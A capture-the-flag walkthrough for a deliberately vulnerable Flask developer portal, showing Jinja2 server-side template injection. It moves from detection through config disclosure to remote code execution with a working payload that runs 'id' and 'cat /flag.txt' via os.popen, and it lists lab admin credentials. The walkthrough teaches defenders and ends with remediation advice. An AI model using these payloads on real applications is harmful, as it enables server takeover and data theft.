# DevForge — Walkthrough

In this challenge, we will apply the concepts introduced in the **Breaking Python Templates: From Injection to Exploitation** workshop to a developer portal. We will explore two SSTI vulnerabilities, understand their different impacts, and examine how they can be combined in a single application.

Follow the [setup instructions](README.md) and open [http://127.0.0.1:5000](http://127.0.0.1:5000).

## 1. Explore the application

DevForge is a developer platform that allows users to create an account and customize their public profile.

Click **Get started — it's free**, register an account, and sign in using the credentials you created.

After signing in, we are redirected to the developer dashboard. Under **Profile settings**, we can find the **Display Name** functionality, which allows us to preview a display name.

Enter a normal value, such as `alice`, and click **Preview**.

Expected output:

```text
@alice will appear on your public profile.
```

Notice that our input is reflected in the preview and that the field has a maximum length of 10 characters.

## 2. Detect Server-Side Template Injection

To determine whether the input is interpreted as template source, submit a simple arithmetic expression in the **Display name** field.

```jinja2
{{7*7}}
```

Expected output:

```text
@49 will appear on your public profile.
```

Instead of displaying our input literally, the application evaluates the expression. This demonstrates that the display name is being interpreted by the template engine.

The application uses Flask and Jinja2, just like the live demonstration from the workshop.

The input length restriction limits the expressions we can submit, but does not prevent SSTI. A character limit is not a substitute for separating template source from user input.

## 3. Understand the information disclosure

The first vulnerability demonstrates how an ordinary profile customization feature can expose application information. Flask makes application configuration available to its templates, and in this challenge that configuration contains the administrator's authentication settings.

```text
{{config}}
```

This illustrates why an SSTI vulnerability can have consequences beyond the feature in which it was originally discovered.

## 4. Explore the Admin Panel

The next stage takes place in the administrator's interface. Use the designated workshop administrator account to continue.

- **Username**: `devforge_admin`
- **Password**: `Bl4ckF0rge#2026!`

The **Admin Panel** contains an **Announcement Banner Editor**. Unlike the Display Name field, this editor accepts a complete HTML/template source and does not impose the same 10-character restriction.

The **Save & Render** button renders the submitted template and displays its result under **Rendered output**.

## 5. Confirm template evaluation in the banner editor

Replace the existing banner source with a harmless arithmetic expression:

```jinja2
{{ 7*7 }}
```

Click **Save & Render**.

Expected output:

```text
49
```

The application evaluates the expression inside the HTML. This confirms that the editor accepts executable template syntax rather than only static announcement text.

An administrator's permission to edit an announcement does not necessarily mean they should have permission to execute arbitrary server-side operations.

## 6. From SSTI to Remote Code Execution

As discussed during the workshop, an unrestricted template environment can expose Python objects and functionality beyond what the application intends to provide.

In this stage, we demonstrate the potential impact of server-side command execution in the challenge environment.

```text
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

Example output:

```text
uid=0(root) gid=0(root) groups=0(root)
```

Any server-side execution occurs with the privileges of the operating system user running the Flask application.

## 7. Retrieve the flag

The final objective of the challenge is to retrieve the workshop flag.

```text
{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
```

Expected output:

```text
FLAG{sst1_1s_fun_but_ch41n1ng_1s_b3tt3r}
```

## Conclusion

Throughout this challenge, we examined how two unsafe template-rendering features can compound one another: information disclosure in a regular user's dashboard and unintended server-side capabilities in an administrator's banner editor.

Although the two features serve different purposes, they share the same root cause: untrusted input is interpreted as template source instead of being treated as data.

The correct approach is to keep template source trusted and pass user-controlled values as template variables. Where user-authored templates are genuinely required, use a suitably restricted rendering environment and expose only the functionality necessary for the feature.
